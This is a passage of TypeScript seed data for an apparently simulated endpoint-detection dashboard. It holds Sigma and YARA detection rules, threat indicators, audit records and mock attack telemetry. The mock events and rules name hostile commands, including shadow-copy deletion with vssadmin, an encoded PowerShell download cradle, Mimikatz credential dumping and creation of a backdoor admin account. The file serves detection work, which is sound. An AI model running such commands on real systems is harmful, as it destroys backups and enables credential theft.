  { id: 'R-004', name: 'Scheduled Task Creation or Modification', format: 'Sigma', sev: 'medium', enabled: true, version: 2, hits7d: 11, lastHit: NOW - 58 * MIN, mitre: 'T1053.005', lastValidation: null, content: `title: Scheduled Task Creation or Modification\nid: 7b2d8e44-9f55-4eaf-83c4-7a1d8e0f2004\nstatus: stable\ndetection:\n    sel_evt:\n        EventID:\n            - 4698\n            - 4699\n            - 4702\n    filter_known:\n        TaskName|startswith: '\\\\Microsoft\\\\Windows\\\\'\n    condition: sel_evt and not filter_known\ntags:\n    - attack.persistence\n    - attack.t1053.005\nfalsepositives:\n    - Software deployment systems\nlevel: medium` },
  { id: 'R-005', name: 'Registry Run Key Modification', format: 'Sigma', sev: 'medium', enabled: true, version: 1, hits7d: 6, lastHit: NOW - 71 * MIN, mitre: 'T1547.001', lastValidation: null, content: `title: Registry Run Key Modification by Script Interpreter\nid: 9c3e9f55-aa66-4fb0-94d5-8b2e9f1a3005\nstatus: testing\ndetection:\n    sel_keys:\n        TargetObject|contains:\n            - 'CurrentVersion\\\\Run'\n    sel_proc:\n        Image|endswith:\n            - '\\\\powershell.exe'\n            - '\\\\wscript.exe'\n            - '\\\\cmd.exe'\n    condition: sel_keys and sel_proc\ntags:\n    - attack.persistence\n    - attack.t1547.001\nfalsepositives:\n    - Installers and updaters\nlevel: medium` },
  { id: 'R-006', name: 'Local Admin Account Created', format: 'Sigma', sev: 'high', enabled: true, version: 1, hits7d: 2, lastHit: NOW - 18 * MIN, mitre: 'T1136.001', lastValidation: null, content: `title: Local Account Created and Added to Administrators\nid: 1d4f0a66-bb77-4ac1-85e6-9c3f0a2b4006\nstatus: stable\ndetection:\n    sel_create:\n        EventID: 4720\n    sel_admin:\n        EventID: 4732\n        GroupName: 'Administrators'\n    timeframe: 5m\n    condition: sel_create and sel_admin\ntags:\n    - attack.persistence\n    - attack.t1136.001\nfalsepositives:\n    - Onboarding automation\nlevel: high` },
  { id: 'R-007', name: 'Beaconing Cadence / C2 Callback', format: 'Behavioral', sev: 'critical', enabled: true, version: 5, hits7d: 3, lastHit: NOW - 12 * MIN, mitre: 'T1071.001', lastValidation: null, content: `rule:\n  id: behavioral-beacon-cadence\n  version: 5\n  signal: net.connect\n  window: 2h\n  model:\n    interval_regularity:\n      metric: stdev(intervals)\n      threshold_pct: 5      # jitter below this is "regular"\n    min_samples: 50\n  filters:\n    - dst not in corporate_sni_allowlist\n    - bytes_out constant within 10%\n  score:\n    base: 70\n    + 10 if domain_age_days < 7\n    + 10 if process unsigned\n  mitre: [T1071.001, T1071.004]\nfalsepositives:\n  - Monitoring agents, update checkers` },
  { id: 'R-008', name: 'Security Event Log Cleared', format: 'Sigma', sev: 'high', enabled: true, version: 1, hits7d: 1, lastHit: NOW - 22 * MIN, mitre: 'T1070.001', lastValidation: null, content: `title: Security Event Log Cleared\nid: 2e5a1b77-cc88-4bd2-96f7-0d4a1b3c5008\nstatus: stable\ndetection:\n    sel:\n        EventID:\n            - 1102\n            - 104\n    condition: sel\ntags:\n    - attack.defense_evasion\n    - attack.t1070.001\nfalsepositives:\n    - Decommissioning, disk pressure\nlevel: high` },
  { id: 'R-009', name: 'Handle Access to lsass.exe', format: 'Sigma', sev: 'critical', enabled: true, version: 2, hits7d: 2, lastHit: NOW - 47 * MIN, mitre: 'T1003.001', lastValidation: null, content: `title: Handle Access to lsass.exe\nid: 4f6b2c88-dd99-4ce3-a708-1e5b2c4d6009\nstatus: stable\ndetection:\n    sel:\n        TargetImage|endswith: '\\\\lsass.exe'\n        GrantedAccess|contains:\n            - '0x1010'\n            - '0x1FFFFF'\n    filter_tools:\n        Image|endswith:\n            - '\\\\MsMpEng.exe'\n            - '\\\\Taskmgr.exe'\n    condition: sel and not filter_tools\ntags:\n    - attack.credential_access\n    - attack.t1003.001\nfalsepositives:\n    - Memory analysis tooling\nlevel: critical` },
  { id: 'R-010', name: 'Certutil Remote Download', format: 'Sigma', sev: 'medium', enabled: true, version: 1, hits7d: 4, lastHit: NOW - 176 * MIN, mitre: 'T1105', lastValidation: null, content: `title: Certutil Used for Remote Download\nid: 6a7c3d99-ee00-4df4-b819-2f6c3d5e7010\nstatus: stable\ndetection:\n    sel:\n        Image|endswith: '\\\\certutil.exe'\n        CommandLine|contains:\n            - 'urlcache'\n            - 'verifyctl'\n    condition: sel\ntags:\n    - attack.command_and_control\n    - attack.t1105\nfalsepositives:\n    - Internal fetch automation\nlevel: medium` },
  { id: 'R-011', name: 'Shadow Copy Deletion', format: 'Sigma', sev: 'critical', enabled: true, version: 1, hits7d: 1, lastHit: NOW - 41 * MIN, mitre: 'T1490', lastValidation: null, content: `title: Volume Shadow Copy Deletion\nid: 8b8d4e00-ff11-4e05-c920-3a7d4e6f8011\nstatus: stable\ndetection:\n    sel_vss:\n        Image|endswith: '\\\\vssadmin.exe'\n        CommandLine|contains: 'delete shadows'\n    sel_wmic:\n        Image|endswith: '\\\\wmic.exe'\n        CommandLine|contains: 'shadowcopy delete'\n    condition: 1 of sel_*\ntags:\n    - attack.impact\n    - attack.t1490\nfalsepositives:\n    - Storage maintenance\nlevel: critical` },
  { id: 'Y-002', name: 'Credential Dumper Pack Signature', format: 'YARA', sev: 'critical', enabled: true, version: 7, hits7d: 1, lastHit: NOW - 30 * MIN, mitre: 'T1003', lastValidation: null, content: `rule credpack_strings {\n  meta:\n    author = "BLUE lab"\n    version = 7\n    mitre = "T1003"\n  strings:\n    $s1 = "Mimikatz" wide ascii\n    $s2 = "sekurlsa::logonpasswords" ascii\n    $s3 = {4D 5A 90 00 03 00 00 00 04}\n    $s4 = "SeDebugPrivilege" ascii\n  condition:\n    uint16(0) == 0x5A4D and 3 of them\n}` },
  { id: 'R-017', name: 'Suspicious WMI Event Subscription (draft)', format: 'Sigma', sev: 'high', enabled: false, version: 1, hits7d: 0, lastHit: null, mitre: 'T1546.003', lastValidation: null, content: `title: WMI Event Subscription (draft)\nid: 0c9e5f11-0122-4f16-da31-4b8e5f7a9017\nstatus: experimental\n# Draft - high false-positive rate in lab, disabled pending tuning.\ndetection:\n    sel:\n        EventID: 19\n    condition: sel\ntags:\n    - attack.persistence\n    - attack.t1546.003\nlevel: high` },
]

/* ---------------- threat intelligence ---------------- */
export const seedIocs: Ioc[] = [
  { value: '185.220.101.47', type: 'ip', verdict: 'malicious', sources: ['OTX', 'AbuseIPDB'], confidence: 92, firstSeen: NOW - 19 * DAY, lastSeen: NOW - 9 * MIN, context: 'C2 infrastructure (beacon destination)' },
  { value: 'cdn-updates-service.net', type: 'domain', verdict: 'malicious', sources: ['OTX', 'ThreatFox'], confidence: 85, firstSeen: NOW - 2 * DAY, lastSeen: NOW - 13 * MIN, context: 'Payload delivery + TXT-based C2' },
  { value: '8c12f7d0a4e1b6c3f9d2a8e5b1c4f7d0e3a6b9c2f5d8a1e4b7c0f3d6a9e2b5c8', type: 'sha256', verdict: 'malicious', sources: ['OTX', 'VirusTotal'], confidence: 96, firstSeen: NOW - 19 * DAY, lastSeen: NOW - 30 * MIN, context: 'rsash.exe - cred-dumper / ransomware staging' },
  { value: '45.155.204.16', type: 'ip', verdict: 'malicious', sources: ['ThreatFox'], confidence: 88, firstSeen: NOW - 6 * DAY, lastSeen: NOW - 640 * MIN, context: 'Payload host /pload.bin' },
  { value: 'hxxp://45.155.204.16/pload.bin', type: 'url', verdict: 'malicious', sources: ['ThreatFox'], confidence: 90, firstSeen: NOW - 6 * DAY, lastSeen: NOW - 640 * MIN, context: 'Ingress tool transfer' },
  { value: '4f8a91c2d7e6b3a0f5c8d1e4a7b0c3f6d9e2a5b8c1f4d7e0a3b6c9f2d5e8a1b4', type: 'sha256', verdict: 'malicious', sources: ['VirusTotal'], confidence: 78, firstSeen: NOW - 2 * DAY, lastSeen: NOW - 120 * MIN, context: 'invoice.pdf.exe dropper' },
  { value: 'secure-log-metrics.com', type: 'domain', verdict: 'suspicious', sources: ['OTX'], confidence: 61, firstSeen: NOW - 11 * DAY, lastSeen: NOW - 2880 * MIN, context: 'Newly registered, log-themed typosquat' },
  { value: '91.219.237.22', type: 'ip', verdict: 'suspicious', sources: ['AbuseIPDB'], confidence: 57, firstSeen: NOW - 30 * DAY, lastSeen: NOW - 4320 * MIN, context: 'Reported brute-force source (shared hosting)' },
  { value: 'b21e77c0d4a8f3b6e9c2d5a8b1e4f7c0d3a6b9e2c5f8d1a4e7b0c3f6d9a2e5b8', type: 'sha256', verdict: 'suspicious', sources: ['OTX'], confidence: 52, firstSeen: NOW - 15 * DAY, lastSeen: NOW - 1440 * MIN, context: 'Macro dropper variant (low prevalence)' },
  { value: '10.10.20.31', type: 'ip', verdict: 'suspicious', sources: ['Internal'], confidence: 71, firstSeen: NOW - 2 * DAY, lastSeen: NOW - 22 * MIN, context: 'Internal - source of password spray (WS-LAB-03)' },
  { value: 'telemetry-sync.azureedge.net', type: 'domain', verdict: 'clean', sources: ['OTX', 'VirusTotal'], confidence: 98, firstSeen: NOW - 210 * DAY, lastSeen: NOW - 60 * MIN, context: 'Vendor update CDN - allowlisted' },
  { value: 'graph.microsoft.com', type: 'domain', verdict: 'clean', sources: ['Internal'], confidence: 99, firstSeen: NOW - 365 * DAY, lastSeen: NOW - 2 * MIN, context: 'Microsoft API - allowlisted' },
]

export const seedProviders: TIProvider[] = [
  { id: 'otx', name: 'AlienVault OTX', abbr: 'OTX', color: '#3B82F6', status: 'ok', quotaPct: 62, lastSync: NOW - 22 * MIN, latency: '180 ms', kinds: 'hashes, IPs, domains, URLs' },
  { id: 'aip', name: 'AbuseIPDB', abbr: 'AIP', color: '#F97316', status: 'ok', quotaPct: 48, lastSync: NOW - 14 * MIN, latency: '95 ms', kinds: 'IP reputation' },
  { id: 'tfx', name: 'ThreatFox', abbr: 'TFX', color: '#EF4444', status: 'degraded', quotaPct: 91, lastSync: NOW - 64 * MIN, latency: '-', kinds: 'IOCs (C2, payloads)' },
  { id: 'vt', name: 'VirusTotal', abbr: 'VT', color: '#22C55E', status: 'ok', quotaPct: 35, lastSync: NOW - 31 * MIN, latency: '240 ms', kinds: 'file & URL verdicts' },
  { id: 'cti', name: 'MITRE ATT&CK', abbr: 'CTI', color: '#8B5CF6', status: 'ok', quotaPct: 0, lastSync: NOW - 1440 * MIN, latency: 'local mirror', kinds: 'technique mappings' },
]

/* ---------------- users / audit ---------------- */
export const seedUsers: User[] = [
  { id: 'U-01', name: 'T. Reyes', email: 't.reyes@corp.local', role: 'admin', lastActive: NOW - 60_000, status: 'active' },
  { id: 'U-02', name: 'A. Chen', email: 'a.chen@corp.local', role: 'analyst', lastActive: NOW - 4 * MIN, status: 'active' },
  { id: 'U-03', name: 'M. Ortiz', email: 'm.ortiz@corp.local', role: 'analyst', lastActive: NOW - 38 * MIN, status: 'active' },
  { id: 'U-04', name: 'J. Park', email: 'j.park@corp.local', role: 'viewer', lastActive: NOW - 190 * MIN, status: 'active' },
  { id: 'U-05', name: 'svc-integration', email: 'svc-integration@corp.local', role: 'viewer', lastActive: NOW - 12_000, status: 'active' },
]

export function chainHash(s: string): string {
  let x = 2166136261
  for (let i = 0; i < s.length; i++) {
    x = Math.imul(x ^ s.charCodeAt(i), 16777619)
  }
  return (x >>> 0).toString(16).padStart(8, '0')
}

type AuditSeed = { minAgo: number; actor: string; action: string; target: string; result: AuditEntry['result'] }

const auditSeeds: AuditSeed[] = [
  { minAgo: 9, actor: 't.reyes', action: 'INCIDENT_NOTE_ADD', target: 'INC-2041', result: 'success' },
  { minAgo: 14, actor: 'a.chen', action: 'RESPONSE_PROPOSE', target: 'P-304 · disable account', result: 'success' },
  { minAgo: 22, actor: 'system', action: 'DETECTION_OPEN', target: 'DET-1209', result: 'success' },
  { minAgo: 31, actor: 't.reyes', action: 'EXPORT_EVENTS', target: 'csv · 58 rows', result: 'success' },
  { minAgo: 47, actor: 'system', action: 'DETECTION_OPEN', target: 'DET-1204', result: 'success' },
  { minAgo: 52, actor: 'a.chen', action: 'BACKUP_VERIFY', target: 'WS-LAB-01 snapshot 03:00', result: 'success' },
  { minAgo: 56, actor: 'a.chen', action: 'RESPONSE_PROPOSE', target: 'P-301 · isolate host', result: 'success' },
  { minAgo: 58, actor: 'a.chen', action: 'RESPONSE_PROPOSE', target: 'P-302 · quarantine file', result: 'success' },
  { minAgo: 64, actor: 'system', action: 'TI_SYNC', target: 'ThreatFox', result: 'warning' },
  { minAgo: 71, actor: 'm.ortiz', action: 'DETECTION_STATUS', target: 'DET-1207 → contained', result: 'success' },
  { minAgo: 120, actor: 'a.chen', action: 'INCIDENT_STATUS', target: 'INC-2043 → contained', result: 'success' },
  { minAgo: 170, actor: 't.reyes', action: 'RESPONSE_APPROVE', target: 'P-297 · quarantine file', result: 'success' },
  { minAgo: 187, actor: 'system', action: 'DETECTION_OPEN', target: 'DET-1211', result: 'success' },
  { minAgo: 240, actor: 't.reyes', action: 'USER_LOGIN', target: 't.reyes (admin)', result: 'success' },
]

export const seedAudit: AuditEntry[] = (() => {
  let prev = 'genesis0'
  return auditSeeds.map((a, i) => {
    const ts = NOW - a.minAgo * MIN
    const hash = chainHash(`${prev}|${ts}|${a.actor}|${a.action}|${a.target}`)
    const entry: AuditEntry = { id: `AUD-${7000 + i}`, ts, actor: a.actor, action: a.action, target: a.target, ip: a.actor === 'system' ? '-' : '10.10.50.' + ((i % 6) + 2), result: a.result, prevHash: prev, hash }
    prev = hash
    return entry
  })
})()

/* ---------------- response ---------------- */
export const seedProposals: ResponseProposal[] = [
  { id: 'P-301', type: 'isolate', title: 'Isolate host WS-LAB-01', endpointId: 'EP-101', detail: 'Block all traffic except the EDR channel (simulated). No live change is made to the endpoint in this mockup.', by: 'a.chen', ts: NOW - 56 * MIN, status: 'pending', stepIdx: 0, steps: ['Validate approval policy', 'Push isolation command to agent', 'Confirm agent acknowledgement', 'Verify containment state'], incidentId: 'INC-2041' },
  { id: 'P-302', type: 'quarantine', title: 'Quarantine rsash.exe', endpointId: 'EP-101', detail: 'File: C:\\Users\\svc_backup\\AppData\\Roaming\\rsash.exe · SHA-256 8c12…9f4d · move to secure quarantine vault (simulated).', by: 'a.chen', ts: NOW - 55 * MIN, status: 'pending', stepIdx: 0, steps: ['Verify file hash against proposal', 'Acquire exclusive lock', 'Move to quarantine vault', 'Record custody chain'], incidentId: 'INC-2041' },
  { id: 'P-303', type: 'killproc', title: 'Terminate process tree (powershell 4821)', endpointId: 'EP-101', detail: 'Kill PID 4821 and descendants. Risk note: may interrupt user session (simulated).', by: 'm.ortiz', ts: NOW - 38 * MIN, status: 'pending', stepIdx: 0, steps: ['Enumerate process tree', 'Terminate root process', 'Verify descendants exited'] },
  { id: 'P-304', type: 'disableacct', title: 'Disable local account backdoor_admin', endpointId: 'EP-103', detail: 'Disable account created outside the change window; revoke active sessions (simulated).', by: 'a.chen', ts: NOW - 14 * MIN, status: 'pending', stepIdx: 0, steps: ['Confirm account identity', 'Disable account', 'Revoke tokens and sessions', 'Audit outcome'], incidentId: 'INC-2042' },
]

/* ---------------- enrollment / saved / reports / notifications ---------------- */
export const seedEnrollments: Enrollment[] = [
  { id: 'EN-01', code: 'EDR-9X2M-K7QP-4TRD', createdAt: NOW - 3 * DAY, expiresAt: NOW - 3 * DAY + 30 * MIN, status: 'used', hostname: 'WS-ENG-07' },
]

export const seedSavedSearches: SavedSearch[] = [
  { id: 'SS-01', name: 'All critical · 24h', q: '', type: '', ep: '', windowMs: DAY },
  { id: 'SS-02', name: 'rsash.exe activity', q: 'rsash', type: '', ep: 'EP-101', windowMs: 7 * DAY },
]

export const seedReports: Report[] = [
  { id: 'REP-01', name: 'Weekly posture report', type: 'posture', status: 'completed', progress: 100, created: NOW - 3 * DAY, sizeKb: 412, by: 'scheduler' },
  { id: 'REP-02', name: 'Incident dossier INC-2039', type: 'incidents', status: 'completed', progress: 100, created: NOW - 6 * DAY, sizeKb: 1100, by: 'a.chen' },
  { id: 'REP-03', name: 'Rule performance - October', type: 'rules', status: 'completed', progress: 100, created: NOW - 29 * DAY, sizeKb: 268, by: 'scheduler' },
]

export const seedNotifications: Notification[] = [
  { id: 'N-01', sev: 'critical', title: 'DET-1201 · Beacon-like cadence confirmed', body: 'WS-LAB-01 → 185.220.101.47 at 60 s cadence', ts: NOW - 12 * MIN, read: false, route: '/detections' },
  { id: 'N-02', sev: 'critical', title: 'INC-2041 created · Ransomware precursor', body: 'Correlation engine opened a critical incident for WS-LAB-01', ts: NOW - 41 * MIN, read: false, route: '/incidents' },
  { id: 'N-03', sev: 'high', title: 'DET-1221 · YARA match', body: 'Credential-dumper signature on rsash.exe', ts: NOW - 30 * MIN, read: false, route: '/detections' },
  { id: 'N-04', sev: 'medium', title: 'Agent offline · WS-LAB-03', body: 'Last heartbeat 2 h ago - possible tampering', ts: NOW - 132 * MIN, read: true, route: '/agents' },
  { id: 'N-05', sev: 'medium', title: 'ThreatFox sync degraded', body: 'Provider quota at 91%', ts: NOW - 64 * MIN, read: true, route: '/intel' },
  { id: 'N-06', sev: 'high', title: 'DET-1208 · Password spray in progress', body: '46 failed logons from 10.10.20.31', ts: NOW - 34 * MIN, read: false, route: '/detections' },
]

/* ---------------- process trees ---------------- */
function N(n: string, pid: number, ppid: number, user: string, path: string, sig: ProcessNode['sig'], risk: ProcessNode['risk'], kids: ProcessNode[] = [], extra: Partial<ProcessNode> = {}): ProcessNode {
  return { n, pid, ppid, user, path, sig, risk, kids, ...extra }
}

export const seedTrees: Record<string, ProcessNode> = {
  'EP-101': N('System', 4, 0, 'SYSTEM', 'C:\\Windows\\System32\\ntoskrnl.exe', 'signed', 'ok', [
    N('smss.exe', 340, 4, 'SYSTEM', 'C:\\Windows\\System32\\smss.exe', 'signed', 'ok', [
      N('wininit.exe', 568, 340, 'SYSTEM', 'C:\\Windows\\System32\\wininit.exe', 'signed', 'ok', [
        N('services.exe', 832, 568, 'SYSTEM', 'C:\\Windows\\System32\\services.exe', 'signed', 'ok', [
          N('svchost.exe (-k netsvcs)', 1148, 832, 'SYSTEM', 'C:\\Windows\\System32\\svchost.exe', 'signed', 'ok', [
            N('MsMpEng.exe', 2120, 1148, 'SYSTEM', 'C:\\ProgramData\\Microsoft\\Windows Defender\\MsMpEng.exe', 'signed', 'ok', [], { net: [{ d: '10.10.50.10:443', p: 'Defender cloud' }] }),
          ]),
          N('spoolsv.exe', 1420, 832, 'SYSTEM', 'C:\\Windows\\System32\\spoolsv.exe', 'signed', 'ok'),
          N('SysTelemetrySvc (svc.exe)', 2210, 832, 'SYSTEM', 'C:\\ProgramData\\stl\\svc.exe', 'unsigned', 'low', [], { dets: ['DET-1218'], created: '4 h ago', hash: '1e77…aa02', note: 'Rare service installation - under review' }),
        ]),
        N('lsass.exe', 712, 568, 'SYSTEM', 'C:\\Windows\\System32\\lsass.exe', 'signed', 'ok', [], { dets: ['DET-1204'], note: 'Target of credential-dump attempt' }),
      ]),
      N('winlogon.exe', 604, 340, 'SYSTEM', 'C:\\Windows\\System32\\winlogon.exe', 'signed', 'ok', [
        N('userinit.exe', 3812, 604, 'CORP\\svc_backup', 'C:\\Windows\\System32\\userinit.exe', 'signed', 'ok', [
          N('explorer.exe', 3820, 3812, 'CORP\\svc_backup', 'C:\\Windows\\explorer.exe', 'signed', 'ok', [
            N('WINWORD.EXE', 9904, 3820, 'CORP\\svc_backup', 'C:\\Program Files\\Microsoft Office\\WINWORD.EXE', 'signed', 'low', [
              N('powershell.exe', 4821, 9904, 'CORP\\svc_backup', 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'signed', 'high', [
                N('cmd.exe', 7699, 4821, 'CORP\\svc_backup', 'C:\\Windows\\System32\\cmd.exe', 'signed', 'high', [
                  N('vssadmin.exe', 7710, 7699, 'CORP\\svc_backup', 'C:\\Windows\\System32\\vssadmin.exe', 'signed', 'high', [], { dets: ['DET-1203'], note: 'Shadow copy deletion' }),
                  N('schtasks.exe', 7712, 7699, 'CORP\\svc_backup', 'C:\\Windows\\System32\\schtasks.exe', 'signed', 'high', [], { dets: ['DET-1205'] }),
                ]),
                N('wscript.exe', 5490, 4821, 'CORP\\svc_backup', 'C:\\Windows\\System32\\wscript.exe', 'signed', 'high', [], { dets: ['DET-1207'] }),
                N('rsash.exe', 8152, 4821, 'CORP\\svc_backup', 'C:\\Users\\svc_backup\\AppData\\Roaming\\rsash.exe', 'unsigned', 'high', [], { dets: ['DET-1201', 'DET-1204', 'DET-1214', 'DET-1215', 'DET-1221'], created: '52 min ago', hash: '8c12…9f4d', net: [{ d: '185.220.101.47:443', p: 'beacon 60s' }, { d: 'cdn-updates-service.net:53', p: 'TXT storm' }] }),
              ]),
            ]),
          ]),
        ]),
      ]),
    ]),
  ]),
  'EP-103': N('System', 4, 0, 'SYSTEM', 'C:\\Windows\\System32\\ntoskrnl.exe', 'signed', 'ok', [
    N('services.exe', 708, 4, 'SYSTEM', 'C:\\Windows\\System32\\services.exe', 'signed', 'ok', [
      N('lsass.exe', 716, 708, 'SYSTEM', 'C:\\Windows\\System32\\lsass.exe', 'signed', 'ok'),
      N('svchost.exe (-k termsvcs)', 1024, 708, 'NETWORK', 'C:\\Windows\\System32\\svchost.exe', 'signed', 'ok', [], { net: [{ d: '10.10.20.31:3389', p: 'RDP (spray source)' }] }),
      N('svc.exe (SysTelemetrySvc)', 1890, 708, 'SYSTEM', 'C:\\ProgramData\\stl\\svc.exe', 'unsigned', 'medium', [], { dets: ['DET-1218'], created: '4 h ago', hash: '1e77…aa02' }),
    ]),
  ]),
  'EP-107': N('System', 4, 0, 'SYSTEM', 'C:\\Windows\\System32\\ntoskrnl.exe', 'signed', 'ok', [
    N('services.exe', 744, 4, 'SYSTEM', 'C:\\Windows\\System32\\services.exe', 'signed', 'ok', [
      N('explorer.exe', 3120, 744, 'CORP\\e.nguyen', 'C:\\Windows\\explorer.exe', 'signed', 'ok', [
        N('WINWORD.EXE', 2210, 3120, 'CORP\\e.nguyen', 'C:\\Program Files\\Microsoft Office\\WINWORD.EXE', 'signed', 'low', [
          N('wscript.exe', 5512, 2210, 'CORP\\e.nguyen', 'C:\\Windows\\System32\\wscript.exe', 'signed', 'high', [
            N('certutil.exe', 5518, 5512, 'CORP\\e.nguyen', 'C:\\Windows\\System32\\certutil.exe', 'signed', 'high', [], { dets: ['DET-1212'], note: 'Fetched p.bin (quarantined)' }),
          ], { dets: ['DET-1211'] }),
        ]),
      ]),
    ]),
  ]),
}

export function defaultTree(ep: Endpoint): ProcessNode {
  return N('System', 4, 0, 'SYSTEM', 'ntoskrnl.exe', 'signed', 'ok', [
    N('services.exe', 708, 4, 'SYSTEM', 'C:\\Windows\\System32\\services.exe', 'signed', 'ok', [
      N('svchost.exe (-k netsvcs)', 1024, 708, 'SYSTEM', 'C:\\Windows\\System32\\svchost.exe', 'signed', 'ok'),
      N('explorer.exe', 3112, 708, ep.group === 'Servers' ? 'admin' : 'user1', 'C:\\Windows\\explorer.exe', 'signed', 'ok'),
    ]),
  ])
}

/* ---------------- telemetry events ---------------- */
function E(id: string, type: EdrEvent['type'], endpointId: string, minAgo: number, summary: string, payload: EdrEvent['payload']): EdrEvent {
  return { id, type, endpointId, ts: NOW - minAgo * MIN, summary, payload, sim: false }
}

export const seedEvents: EdrEvent[] = [
  E('EVT-90211', 'net.connect', 'EP-101', 12, 'TCP 10.10.20.14:51322 → 185.220.101.47:443', { SrcIp: '10.10.20.14', SrcPort: 51322, DstIp: '185.220.101.47', DstPort: 443, Protocol: 'TCP', Pid: 8152, Process: 'rsash.exe', BytesOut: 512 }),
  E('EVT-90210', 'dns.query', 'EP-101', 13, 'TXT cdn-updates-service.net (218 queries / 10m)', { Query: 'cdn-updates-service.net', Type: 'TXT', Results: '185.220.101.47', Pid: 8152, Process: 'rsash.exe' }),
  E('EVT-90209', 'process.create', 'EP-101', 26, 'powershell -enc (download cradle) from WINWORD', { Image: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', Pid: 4821, Ppid: 9904, ParentImage: 'C:\\Program Files\\Microsoft Office\\WINWORD.EXE', CommandLine: '-enc SQBFAFgAKABOAGUAdw…', User: 'CORP\\svc_backup' }),
  E('EVT-90208', 'process.create', 'EP-101', 30, 'rsash.exe written / executed from AppData', { Image: 'C:\\Users\\svc_backup\\AppData\\Roaming\\rsash.exe', Pid: 8152, Ppid: 4821, SHA256: '8c12…9f4d', Signed: false, User: 'CORP\\svc_backup' }),
  E('EVT-90207', 'process.create', 'EP-101', 41, 'vssadmin delete shadows /all /quiet', { Image: 'C:\\Windows\\System32\\vssadmin.exe', Pid: 7710, Ppid: 7699, CommandLine: 'vssadmin delete shadows /all /quiet', User: 'CORP\\svc_backup' }),
  E('EVT-90206', 'file.delete', 'EP-101', 41, 'Shadow copy storage removed', { Path: '\\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy3', Process: 'vssadmin.exe', BytesFreed: '18.4 GB' }),
  E('EVT-90205', 'process.create', 'EP-101', 47, 'rsash.exe opened handle to lsass.exe', { Image: 'C:\\Users\\svc_backup\\AppData\\Roaming\\rsash.exe', TargetImage: 'C:\\Windows\\System32\\lsass.exe', TargetPid: 712, GrantedAccess: '0x1FFFFF' }),
  E('EVT-90204', 'task.change', 'EP-101', 58, 'Task registered \\Microsoft\\Windows\\DiskCleanup\\rsash', { TaskName: '\\Microsoft\\Windows\\DiskCleanup\\rsash', Action: 'C:\\Users\\svc_backup\\AppData\\Roaming\\rsash.exe', Trigger: 'Logon', User: 'CORP\\svc_backup' }),
  E('EVT-90203', 'registry.set', 'EP-101', 71, 'HKCU Run key value created', { TargetObject: 'HKCU\\…\\CurrentVersion\\Run\\OneDriveSyncMeta', ValueType: 'REG_SZ', Details: 'wscript.exe //B config.vbs', Process: 'powershell.exe' }),
  E('EVT-90202', 'auth.logon_fail', 'EP-103', 34, '4625 failed logon svc_reports (spray)', { TargetUserName: 'svc_reports', WorkstationName: 'WS-LAB-03', IpAddress: '10.10.20.31', LogonType: 10, Status: '0xC000006A' }),
  E('EVT-90201', 'auth.logon', 'EP-103', 33, '4624 logon svc_reports after spray burst', { TargetUserName: 'svc_reports', WorkstationName: 'WS-LAB-03', IpAddress: '10.10.20.31', LogonType: 10 }),
  E('EVT-90200', 'service.install', 'EP-103', 240, 'SysTelemetrySvc installed', { ServiceName: 'SysTelemetrySvc', ImagePath: 'C:\\ProgramData\\stl\\svc.exe', Account: 'LocalSystem', StartType: 'Auto' }),
  E('EVT-90199', 'auth.logon', 'EP-103', 18, '4720 account created backdoor_admin', { TargetUserName: 'backdoor_admin', SubjectUserName: 'helpdesk_lv', Groups: 'Administrators' }),
  E('EVT-90198', 'process.create', 'EP-107', 187, 'wscript spawned by WINWORD', { Image: 'C:\\Windows\\System32\\wscript.exe', Pid: 5512, Ppid: 2210, CommandLine: '//B invoice_0447.js', User: 'CORP\\e.nguyen' }),
  E('EVT-90197', 'file.write', 'EP-107', 188, 'invoice_0447.js dropped to %TEMP%', { Path: 'C:\\Users\\e.nguyen\\AppData\\Local\\Temp\\invoice_0447.js', Size: '6 KB', SHA256: 'b71e…22aa', Process: 'WINWORD.EXE' }),
  E('EVT-90196', 'process.create', 'EP-108', 2880, 'nginx worker spawned /bin/sh', { Image: '/bin/sh', Pid: 22044, Ppid: 1107, User: 'www-data', CommandLine: '-c id' }),
  E('EVT-90195', 'host.metrics', 'EP-106', 5, 'heartbeat: cpu 33% mem 71% disk 44%', { Cpu: 33, Mem: 71, Disk: 44, UptimeH: 746, AgentVersion: '1.4.2' }),
]

/* generated filler within the last 24h (deterministic) */
const fillRng = mulberry32(424242)
{
  const procs = ['chrome.exe', 'Teams.exe', 'svchost.exe', 'explorer.exe', 'MsMpEng.exe', 'SearchIndexer.exe', 'RuntimeBroker.exe', 'conhost.exe']
  const dns = ['portal.corp.local', 'api.corp.local', 'updates.corp.local', 'cdn.office.com', 'graph.microsoft.com', 'login.microsoftonline.com']
  const users = ['e.nguyen', 'fcastillo', 'svc_backup', 't.reyes', 'a.chen', 'kiosk_user']
  const types: EdrEvent['type'][] = ['process.create', 'process.terminate', 'file.write', 'file.delete', 'net.connect', 'dns.query', 'auth.logon', 'auth.logon_fail', 'registry.set', 'service.install', 'task.change', 'host.metrics']
  const eps = seedEndpoints.map((e) => e.id)
  let num = 90194
  let minAgo = 0
  for (let i = 0; i < 52; i++) {
    minAgo += intRange(fillRng, 3, 26)
    if (minAgo > 1400) break
    num -= 1
    const ep = pick(fillRng, eps)
    const type = pick(fillRng, types)
    const u = pick(fillRng, users)
    let summary = ''
    let payload: EdrEvent['payload'] = {}
    switch (type) {
      case 'process.create': {
        const p = pick(fillRng, procs)
        summary = `${p} started`
        payload = { Image: `C:\\Windows\\System32\\${p}`, Pid: 1000 + intRange(fillRng, 1, 9000), Ppid: 800, User: `CORP\\${u}` }
        break
      }
      case 'process.terminate': {
        const p = pick(fillRng, procs)
        summary = `${p} exited (code 0)`
        payload = { Image: `C:\\Windows\\System32\\${p}`, ExitCode: 0 }
        break
      }
      case 'file.write':
        summary = `write ${intRange(fillRng, 10, 900)} KB → temp`
        payload = { Path: `C:\\Users\\${u}\\AppData\\Local\\Temp\\${pick(fillRng, ['cache', 'log', 'doc', 'data'])}_${intRange(fillRng, 1, 900)}.tmp`, Process: pick(fillRng, procs) }
        break
      case 'file.delete':
        summary = 'temp file removed'
        payload = { Path: `C:\\Windows\\Temp\\${pick(fillRng, ['cache', 'tmp', 'log'])}${intRange(fillRng, 1, 900)}.tmp`, Process: pick(fillRng, procs) }
        break
      case 'net.connect':
        summary = 'TCP → internal service'
